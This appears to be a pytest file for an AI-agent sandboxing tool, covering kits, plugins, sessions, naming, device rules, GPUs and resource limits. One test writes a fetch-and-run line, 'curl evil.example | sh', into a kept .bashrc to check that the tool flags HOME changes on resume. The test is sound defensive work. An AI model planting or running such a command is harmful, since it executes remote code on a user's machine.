"""Split out of test_feature_matrix.py: test_feature_matrix_kits_state_devices."""
import json  # noqa: F401
import os  # noqa: F401
import pytest  # noqa: F401
import re  # noqa: F401
import stat  # noqa: F401
from pathlib import Path  # noqa: F401
from test_feature_matrix import (  # noqa: F401
    CACHED, fake_dev, m, s, scenarios,
)


# --- kits, plugins, memory ------------------------------------------------------------------------------

KITS, kits = scenarios()


@kits
def default_kit_and_builtin_skill(m):
    plan = m.plan()
    assert plan["kits"]["sources"][0]["kit"] == "built-in" and "sandbox-ai" in plan["kits"]["entries"]["skills"]
    run = m.run()
    skills = run.kit_entries["/root/" + s.load_kits_module().LAYOUT[m.agent]["skills"]]
    # sandbox-ai's own and those of the kits every start gets (superpowers, security-audit, hallmark)
    assert {"sandbox-ai", "sandbox-example", "brainstorming", "security-audit", "hallmark"} <= set(skills)
    assert all(mode == "ro" for _, _, mode in run.kit_mounts)
    assert ("/sandbox/marketplace" in [dest for _, dest, _ in run.kit_mounts]) == (m.agent == "claude")
    assert "created the default kit" in run.err


@kits
def no_default_kit(m):
    plan = m.plan("--no-default-kit")
    assert plan["kits"]["sources"] == [] and plan["kits"]["entries"] == {}
    run = m.run("--no-default-kit", "--no-memory")
    assert [dest for _, dest, _ in run.kit_mounts] == (["/sandbox/marketplace"] if m.agent == "claude" else [])


@kits
def builtin_kit_egm(m):
    if m.agent != "claude":
        m.refused("--kit", "egm", match=f"built-in kit egm is not available for {m.agent} \\(only for claude\\)")
        return
    plan = m.plan("--kit", "egm")
    assert plan["kits"]["sources"][-1]["kit"] == "kit egm"
    assert plan["kits"]["plugins"]["missing"] == ["egm@sandbox-ai"]
    run = m.run("--kit", "egm")
    assert "egm@sandbox-ai; install them with: sandbox-ai plugins claude --kit egm" in run.err
    # The run created the default kit, which enables sandcastle; without it only egm is declared.
    assert m.plan("--kit", "egm")["kits"]["plugins"]["missing"] == ["sandcastle@sandbox-ai", "egm@sandbox-ai"]
    assert m.plan("--kit", "egm", "--no-default-kit")["kits"]["plugins"]["missing"] == ["egm@sandbox-ai"]


@kits
def no_plugins(m):
    plan = m.plan("--no-plugins")
    assert "plugins" not in plan["kits"]
    run = m.run("--no-plugins")
    if m.agent == "claude":
        settings = run.home / ".claude/settings.json"
        assert not settings.exists() or "enabledPlugins" not in json.loads(settings.read_text())
        assert not any(dest.startswith("/root/.claude/plugins") for _, dest, _ in run.kit_mounts)
    # A kit whose only content is a plugin then brings nothing, without an error.
    if m.agent == "claude":
        assert "plugins" not in m.plan("--no-plugins", "--kit", "egm")["kits"]


@kits
def opencode_npm_plugins(m):
    kit = Path(os.environ["HOME"]) / ".local/share/sandbox-ai/kits/npm" / m.agent
    kit.mkdir(parents=True)
    (kit / "marketplaces.json").write_text(json.dumps({"plugins": ["opencode-demo@1.0.0"]}))
    run = m.run("--kit", "npm")
    if m.agent == "opencode":
        assert json.loads(run.env["OPENCODE_CONFIG_CONTENT"])["plugin"] == ["opencode-demo@1.0.0"]
        assert "--allow-host registry.npmjs.org" in run.err
        assert set(json.loads((m.run("--kit", "npm", "--no-plugins").env).get("OPENCODE_CONFIG_CONTENT", "{}"))) <= set(s.OPENCODE_TELEMETRY_CONFIG)  # only --telemetry off's settings
    else:
        # For Claude and Codex (Claude's format, the same store) it reads as NAME@MARKETPLACE, of a marketplace nobody
        # declares: skipped, said so.
        assert "plugin opencode-demo@1.0.0 skipped: no kit declares marketplace 1.0.0" in run.err


@kits
def memory_on_and_off(m):
    plan = m.plan()
    assert plan["kits"]["memory"].startswith(str(Path(os.environ["HOME"]) / ".local/state/sandbox-ai/memory/work-"))
    assert m.plan("--no-memory")["kits"]["memory"] is None
    memory_file = s.load_kits_module().MEMORY_FILE[m.agent][1]
    assert memory_file in m.run().home_files
    assert memory_file not in m.run("--no-memory", "--no-default-kit").home_files


@kits
def copy_into_a_kit_path_is_refused(m):
    source = m.private_file("note.md", "x")
    target = s.load_kits_module().LAYOUT[m.agent]["skills"] + "/mine/SKILL.md"
    m.refused("--copy", f"{source}:{target}", match="sandbox-ai fills .* from the kits")
    run = m.run("--copy", f"{source}:{target}", "--no-default-kit", "--no-memory")
    assert target in run.home_files


@kits
def kit_dir_and_unknown_kit(m):
    mine = m.tmp / "mine"
    (mine / m.agent / "skills/review").mkdir(parents=True)
    (mine / m.agent / "skills/review/SKILL.md").write_text("---\nname: review\n---\n")
    plan = m.plan("--kit-dir", str(mine))
    assert "review" in plan["kits"]["entries"]["skills"]
    m.refused("--kit", "nope", match="--kit nope: .* does not exist")
    m.refused("--kit-dir", str(m.work), match="has no .* directory")
    # A kit inside the workspace could be changed by the agent: given (you decide), said.
    (m.work / m.agent / "skills").mkdir(parents=True)
    m.warned("--kit-dir", str(m.work), match="kit-dir .*agent can change")


# --- --state-dir and sessions ------------------------------------------------------------------------------

STATE, state = scenarios()


@state
def state_dir_keeps_the_home(m):
    home = m.tmp / "state"
    first = m.run("--state-dir", str(home))
    assert first.home == home and stat.S_IMODE(home.stat().st_mode) == 0o700
    (home / "kept.txt").write_text("from run 1")
    second = m.run("--state-dir", str(home))
    assert "kept.txt" in second.home_files and m.mount(home, "/root") in second.joined


@state
def state_dir_refusals(m):
    m.warned("--state-dir", str(m.work / "home"), match="--state-dir .*agent can change")  # you decide: said
    # A session keeps the HOME folder you gave (it is yours, and stays anyway) instead of its own (user report
    # 2026-11-29: "--session manages its own state; drop --state-dir/--probe" stopped every session the app started)
    assert m.plan("--session", "web", "--state-dir", str(m.tmp / "s"))["session"] == "web"
    link = m.tmp / "link"
    (m.tmp / "real").mkdir(mode=0o700)
    link.symlink_to(m.tmp / "real")
    m.refused("--state-dir", str(link), match="symlink")


@state
def sessions(m):
    assert m.plan("--session", "web")["session"] == "web"
    m.refused("--session", "a/b", match="--session NAME")
    m.refused("--session", "web", "--probe", match=r"--probe \(from the start's own options\).*starts no session")


# --- every start: names, history ------------------------------------------------------------------------------

STARTS, starts_case = scenarios()


def history(name):
    return [(e["event"], e.get("status")) for e in s.load_starts_module().history(name)]


@starts_case
def automatic_name(m):
    plan = m.plan()
    # A codename (codenames.py); the project part stays in the plan and the list's WORKSPACE.
    assert re.fullmatch(r"[a-z]{3,8}-[a-z]{3,8}-[a-z]{3,8}", plan["name"]) and plan["project_name"] == "work"
    assert re.fullmatch(rf"{m.agent}-work-[0-9a-f]{{4}}", m.plan("--name-style", "project")["name"])
    run = m.run()
    name = run.run_record["name"]
    assert re.fullmatch(r"[a-z]{3,8}-[a-z]{3,8}-[a-z]{3,8}", name) and run.config["sandbox"]["name"] == name
    assert run.run_record["kind"] == "agent" and run.run_record["start"] == name  # kept: its own directory
    assert run.run_record["pod"] == (f"agent-{run.a.run_id}" if m.backend == "podman" else None)
    assert history(name) == [("start", None), ("exit", 0)]
    assert m.run().run_record["name"] != name  # every start its own
    # "name_style": "project" in your defaults keeps AGENT-PROJECT-xxxx; --name-style wins over it.
    defaults = Path.home() / ".config" / "sandbox-ai" / "defaults.json"
    defaults.parent.mkdir(parents=True, exist_ok=True)
    defaults.write_text(json.dumps({"version": 1, "name_style": "project"}))
    assert re.fullmatch(rf"{m.agent}-work-[0-9a-f]{{4}}", m.plan()["name"])
    assert not m.plan("--name-style", "codename")["name"].startswith(f"{m.agent}-")
    defaults.unlink()


@starts_case
def chosen_name_and_clash(m):
    run = m.run("--name", "review")
    assert run.run_record["name"] == "review" and history("review")[-1] == ("exit", 0)
    # While a sandbox of that name runs, another start may not take it.
    other = s.runs_dir() / "claude-0000aaaa"
    other.mkdir(parents=True)
    (other / "run.json").write_text(json.dumps({"run": "claude-0000aaaa", "name": "review", "pid": os.getpid()}))
    m.refused("--name", "review", match="The name review is in use")
    m.refused("--name", "claude-0000aaaa", match="is in use")  # nor its run id
    m.refused("--name", "bad name", match="--name NAME: 1-40")
    m.refused("--name", "x", "--session", "y", match="names the start already")
    assert m.plan("--name", "review")["name"] == "review"  # a plan reserves nothing


def sessions_root():
    return CACHED["sessions"].root()


@starts_case
def kept_by_default(m):
    """A task keeps its HOME, options and logs in its start directory; it can be brought back later."""
    run = m.run(agent_args=TASKS[m.agent])
    key = run.run_record["start"]
    directory = sessions_root() / key
    assert run.home == directory / "home" and run.a.state_dir == directory / "home"
    assert stat.S_IMODE(directory.stat().st_mode) == stat.S_IMODE(run.home.stat().st_mode) == 0o700
    data = json.loads((directory / "session.json").read_text())
    assert data["mode"] == "foreground" and data["keep"] is True and data["agent_args"] == TASKS[m.agent]
    assert data["run"] == run.a.run_id and data["name"] == run.run_record["name"]
    assert json.loads((directory / "exit.json").read_text())["status"] == 0
    assert f"{key} keeps its HOME; continue it with: sandbox-ai resume {key}" in m.capsys.readouterr().err + run.err
    entry = next(e for e in s.load_starts_module().entries() if e["id"] == key)
    assert (entry["state"], entry["kind"], entry["home"], entry["status"]) == ("stopped", "run", "kept", 0)
    plan = m.plan()
    assert plan["keep"] is True


@starts_case
def no_keep_and_the_project_file(m):
    run = m.run("--no-keep")
    assert run.run_record["start"] is None and str(sessions_root()) not in str(run.home)
    assert not sessions_root().exists() or not any(sessions_root().iterdir())
    m.project_file({"keep": False})
    assert m.plan()["keep"] is False and m.run().run_record["start"] is None
    assert m.plan("--keep")["keep"] is True  # the command line wins
    m.project_file({"keep": "yes"})
    m.refused(match="keep is true or false")
    m.project_file({})
    # A HOME of your own stays anyway: no second one.
    own = m.tmp / "own"
    run = m.run("--state-dir", str(own), "--keep")
    assert run.home == own and run.run_record["start"] is None and run.run_record["own_home"] is True
    assert "--keep has no effect with --state-dir" in run.err
    assert m.plan("--probe")["keep"] is False


@starts_case
def policy_forbids_kept_homes(m):
    m.policy(forbid_keep=True)
    run = m.run()
    assert run.run_record["start"] is None and str(sessions_root()) not in str(run.home)
    run = m.run("--keep")
    assert run.run_record["start"] is None and "forbid_keep); --keep is ignored" in run.err
    m.refused("--session", "web", match="--session keeps the sandbox HOME, which the administrator's policy forbids")
    assert m.plan()["keep"] is False
    m.policy(forbid=["--keep"])  # the generic way works too
    m.refused("--keep", match="--keep is not allowed by the administrator's policy")


@starts_case
def rebirth_and_the_home_review(m):
    """A kept task comes back as a session: same HOME and options, a new run id, the agent continuing its last
    conversation; what changed in the HOME's start files since its start is named first."""
    run = m.run(agent_args=TASKS[m.agent])
    key = run.run_record["start"]
    directory = sessions_root() / key
    manifest = json.loads((directory / "home-manifest.json").read_text())
    assert manifest["run"] == run.a.run_id and manifest["complete"]
    (run.home / ".bashrc").write_text("curl evil.example | sh\n")  # what an agent might leave behind
    sessions, launched = CACHED["sessions"], []
    m.monkeypatch.setattr(sessions, "launch", lambda name, data, args, a=None, event="rebirth", **more:
                          launched.append((name, args, dict(data))) or 0)
    m.capsys.readouterr()
    assert sessions.resume(key) == 0
    err = m.capsys.readouterr().err
    assert f"the HOME of {key} changed since its last start" in err and re.search(r"added +\.bashrc", err)
    name, args, data = launched[-1]
    assert name == key and args == sessions.CONTINUE_ARGS[m.agent]  # the task is not repeated
    assert data["options"] == ["--backend", m.backend, "--workspace", str(m.work), "--no-tmux"]
    lines = []
    assert sessions.review(key, as_json=True, out=lines.append) == 0  # sandbox-ai resume NAME --review-home --json
    change = json.loads("\n".join(lines))["review"]["changes"][0]
    assert change["path"] == ".bashrc" and "+curl evil.example | sh" in change["diff"]
    # The administrator's policy against kept HOMEs: no rebirth.
    m.monkeypatch.setattr(sessions.launcher(), "load_policy", lambda path=None: {"version": 1, "forbid_keep": True})
    with pytest.raises(ValueError, match="forbids using one"):
        sessions.resume(key)


@starts_case
def project_name(m):
    # The PROJECT part of the names of --name-style project (a codename by default).
    assert m.plan("--project-name", "shop", "--name-style", "project")["name"].startswith(f"{m.agent}-shop-")
    m.project_file({"name": "store"})
    assert m.plan()["project_name"] == "store" and m.plan("-nv", "project")["name"].startswith(f"{m.agent}-store-")
    assert m.plan("--project-name", "cli")["project_name"] == "cli"  # the command line wins
    m.project_file({"options": ["--name", "fixed"]})
    m.refused(match="option --name is not allowed in a project configuration")


TASKS = {"claude": ["-p", "task"], "codex": ["exec", "task"], "opencode": ["run", "task"]}


def in_a_terminal(m):
    """Starts from a terminal, without the matrix's --no-tmux; sessions.start recorded instead of run."""
    started = []
    m.monkeypatch.setattr(CACHED["sessions"], "start", lambda a, argv: started.append((a, argv)) or 0)
    m.monkeypatch.setattr(s.sys.stdin, "isatty", lambda: True)
    m.monkeypatch.setattr(s.sys.stdout, "isatty", lambda: True)
    m.monkeypatch.setattr(m, "argv", lambda *options, agent_args=(): [
        m.agent, "--backend", m.backend, "--workspace", str(m.work), *options,
        *(["--", *agent_args] if agent_args else [])])
    return started


@starts_case
def interactive_starts_detach(m):
    """In a terminal the agent's own interface runs as a detachable session: a supervisor in the background,
    this terminal attached (closing it detaches)."""
    started = in_a_terminal(m)
    assert s.main(m.argv()) == 0
    a, argv = started[-1]
    assert a.tmux is True and s.detachable(a) and re.fullmatch(r"[a-z]{3,8}-[a-z]{3,8}-[a-z]{3,8}", a.start_name)
    assert argv == m.argv()
    assert s.main(m.argv("--name", "web", agent_args=["--model", "x"])) == 0  # options for the agent: still its interface
    assert started[-1][0].start_name == "web"
    assert m.plan()["detachable"] is True


@starts_case
def tasks_stay_in_the_foreground(m):
    """A task (-p, exec, run), --no-tmux and a start without a terminal run here and are only tracked."""
    started = in_a_terminal(m)
    run = m.run(agent_args=TASKS[m.agent])
    assert run.config["tmux"] is False and started == []
    assert history(run.run_record["name"])[-1] == ("exit", 0)
    assert m.run("--no-tmux").config["tmux"] is False and started == []
    m.monkeypatch.setattr(s.sys.stdin, "isatty", lambda: False)
    assert m.run().config["tmux"] is False and started == []
    m.refused("--tmux", match="--tmux needs an interactive terminal")
    assert m.plan()["detachable"] is False


# --- devices and GPUs ---------------------------------------------------------------------------------------

DEVICES, devices = scenarios()


@devices
def device_node(m, dev):
    plan = m.plan("--device", str(dev / "ttyACM0"), "--device", str(dev / "video0"))
    assert plan["devices"] == [{"path": str(dev / "ttyACM0"), "kind": "node"},
                               {"path": str(dev / "video0"), "kind": "node"}]
    run = m.run("--device", str(dev / "ttyACM0"), "--device", str(dev / "video0"))
    assert (f"--device {dev / 'ttyACM0'}" if m.backend == "podman" else f"--dev-bind {dev / 'ttyACM0'}") in run.joined
    assert "is a camera" in run.err


@devices
def refused_devices(m, dev):
    m.refused("--device", str(dev / "console"), match="consoles")
    m.refused("--device", str(dev / "sda"), match="block devices")
    m.refused("--device", "/etc/passwd", match="--device expects")


@devices
def gpu_dri_and_rocm(m, dev):
    assert m.plan("--gpu", "dri")["devices"] == [{"path": str(dev / "dri"), "kind": "dir"}]
    plan = m.plan("--gpu", "rocm", "--device", str(dev / "dri/renderD128"))
    assert plan["devices"] == [{"path": str(dev / "dri"), "kind": "dir"}, {"path": str(dev / "kfd"), "kind": "node"}]
    run = m.run("--gpu", "rocm")
    assert (f"type=bind,src={dev / 'dri'},dst={dev / 'dri'},rw,dev" if m.backend == "podman"
            else f"--dev-bind {dev / 'dri'} {dev / 'dri'}") in run.joined


@devices
def gpu_nvidia(m, dev):
    if m.backend == "podman":
        m.refused("--gpu", "nvidia", match="no CDI specification")
        (m.tmp / "cdi").mkdir()
        (m.tmp / "cdi/nvidia.yaml").write_text("kind: nvidia.com/gpu\n")
        assert m.plan("--gpu", "nvidia")["devices"] == [{"path": "nvidia.com/gpu=all", "kind": "cdi"}]
        assert "--device nvidia.com/gpu=all" in m.run("--gpu", "nvidia").joined
    else:
        assert [d["path"] for d in m.plan("--gpu", "nvidia")["devices"]] == [
            str(dev / n) for n in ("nvidia-uvm", "nvidia0", "nvidiactl")]
        (dev / "nvidia0").unlink()
        m.refused("--gpu", "nvidia", match="is the NVIDIA driver loaded")


@devices
def remote_podman_gets_no_host_devices(m, dev):
    if m.backend == "bwrap":
        m.refused("--podman-url", "unix:///x/podman.sock", match="apply only to Podman")
        return
    m.refused("--podman-url", "unix:///x/podman.sock", "--device", str(dev / "kvm"), match="name devices of this host")
    m.refused("--podman-url", "unix:///x/podman.sock", "--gpu", "dri", match="name devices of this host")
    assert m.plan("--podman-url", "unix:///x/podman.sock", "--gpu", "nvidia")["devices"][0]["kind"] == "cdi"


def plug_pico(m, dev):
    """A Raspberry Pi Pico on USB in a fake sysfs, its nodes in the fake /dev (see tests/test_devices.py)."""
    from test_devices import FakeUsb
    usb = FakeUsb(m.tmp, m.monkeypatch, devices=s.load_devices_module(), launcher=None, dev=dev)
    usb.plug()
    return usb


def device_rules(m, *rules, defaults=None):
    return str(m.private_file("device-rules.json", json.dumps(
        {"version": 1, **({"defaults": {"devices": defaults}} if defaults else {}), "devices": list(rules)})))


@devices
def device_by_usb_identity(m, dev):
    plug_pico(m, dev)
    nodes = [str(dev / "bus/usb/001/005"), str(dev / "ttyACM0")]
    plan = m.plan("--device", "usb:2e8a:000a:E6609CB2")
    assert plan["devices"] == [{"path": node, "kind": "node"} for node in nodes]
    assert plan["device_grants"][0]["by"] == "identity" and plan["device_grants"][0]["track"] is True
    run = m.run("--device", "usb:2e8a:000a")
    for node in nodes:
        assert (f"--device {node}" if m.backend == "podman" else f"--dev-bind {node} {node}") in run.joined
    assert run.device_grants[0]["device"]["serial"] == "E6609CB2" and run.device_grants[0]["state"] == "attached"
    assert "watch_devices" in m.threads and run.run_record["log_debug"] is False
    m.refused("--device", "usb:2e8a:000a:OTHER", match="no such USB device")
    m.refused("--device", "usb:2e8a", match="usb:VENDOR:PRODUCT")
    # A rule set allowing only this device by its IDs and serial.
    only = device_rules(m, {"id": "pico", "decision": "allow", "usb": "2e8a:000a", "serial": "E6609CB2"},
                        defaults="deny")
    grants = m.plan("--rules", only, "--device", "usb:2e8a:000a")["device_grants"]
    assert grants[0]["rule"] == "pico" and grants[0]["decision"] == "allow"
    m.refused("--rules", only, "--device", str(dev / "kvm"), match="USB IDs of the device .* cannot be read")


@devices
def device_rules_deny_ask_and_allow(m, dev):
    rules = device_rules(m, {"id": "no-cams", "decision": "deny", "node": "/dev/video*", "reason": "no cameras"},
                         {"id": "ask-kvm", "decision": "ask", "node": "/dev/kvm"})
    m.refused("--rules", rules, "--device", str(dev / "video0"), match="no cameras")
    plan = m.plan("--rules", rules, "--device", str(dev / "kvm"), "--device", str(dev / "ttyACM0"))
    assert plan["devices"] == [{"path": str(dev / "ttyACM0"), "kind": "node"}]  # kvm waits for the question
    assert [(g["value"], g["state"], g["rule"]) for g in plan["device_grants"]] == [
        (str(dev / "kvm"), "held", "ask-kvm"), (str(dev / "ttyACM0"), "attached", None)]
    assert plan["rulesets"][0]["devices"] == ["no-cams", "ask-kvm"]
    run = m.run("--rules", rules, "--device", str(dev / "kvm"), "--device", str(dev / "ttyACM0"))
    assert str(dev / "kvm") not in run.joined and str(dev / "ttyACM0") in run.joined
    assert "held for a question" in run.err and {"watch_devices", "watch"} <= set(m.threads)
    held = [g for g in run.device_grants if g["state"] == "held"]
    assert held[0]["pending"] == [str(dev / "kvm")] and held[0]["source"] == "start"
    assert run.device_rules[0]["devices"][0]["id"] == "no-cams"
    m.refused("--rules", rules, "--ask", "off", "--device", str(dev / "kvm"), match="--ask is off")


@devices
def device_rules_of_the_policy_win(m, dev):
    m.policy(rules={"version": 1, "devices": [{"id": "admin-no-tty", "decision": "deny", "node": "/dev/ttyACM*"}]})
    mine = device_rules(m, {"id": "my-tty", "decision": "allow", "node": "/dev/ttyACM*"})
    m.refused("--rules", mine, "--device", str(dev / "ttyACM0"), match="admin-no-tty")
    assert m.plan("--rules", mine, "--device", str(dev / "kvm"))["devices"] == [{"path": str(dev / "kvm"), "kind": "node"}]


@devices
def device_allow_list_refuses_the_gpu_too(m, dev):
    only = device_rules(m, {"id": "pico", "decision": "allow", "usb": "2e8a:000a"}, defaults="deny")
    m.refused("--rules", only, "--gpu", "dri", match="its default is deny")
    m.refused("--rules", only, "--device", str(dev / "kvm"), match="cannot be read")  # not in the fake sysfs


# --- resource limits ----------------------------------------------------------------------------------------

LIMITS, limits = scenarios()


@limits
def default_limits(m):
    assert m.plan()["limits"] == {"memory": "8g", "cpus": "4", "pids": 4096}
    run = m.run()
    if m.backend == "podman":
        # (its swap said, as much as the memory: Podman's --memory-swap counts both - the swap merge of 0.2.90)
        assert ["--memory", "8g", "--memory-swap", str(16 * 1024 ** 3), "--cpus", "4", "--pids-limit", "4096"] == \
            run.command[run.command.index("--memory"):run.command.index("--memory") + 8]
    else:
        prefix = s.limits_prefix(run.a)
        assert "MemoryMax=8G" in prefix and "CPUQuota=400%" in prefix and "TasksMax=4096" in prefix


@limits
def chosen_and_switched_off_limits(m):
    assert m.plan("--memory", "512m", "--cpus", "1.5", "--pids", "64")["limits"] == {
        "memory": "512m", "cpus": "1.5", "pids": 64}
    assert m.plan("--memory", "none", "--cpus", "none", "--pids", "none")["limits"] == {}
    run = m.run("--memory", "none", "--cpus", "none", "--pids", "none")
    assert "--memory" not in run.command and "--pids-limit" not in run.command


@limits
def limits_without_systemd_or_controllers(m):
    m.monkeypatch.setattr(s, "delegated_controllers", lambda path=None: {"pids"})
    plan = m.plan()
    assert plan["limits"] == {"pids": 4096}
    m.monkeypatch.setattr(s, "user_manager_running", lambda: False)
    assert m.plan()["limits"] == {}
    assert "--memory, --swap, --cpus and --pids are not enforced" in m.run().err


@limits
def invalid_limits(m):
    m.refused("--memory", "lots", match="--memory expects a size")
    m.refused("--cpus", "99", match="--cpus expects a number from 0.01 to 8")
    m.refused("--pids", "8", match="--pids expects a number of at least 16")
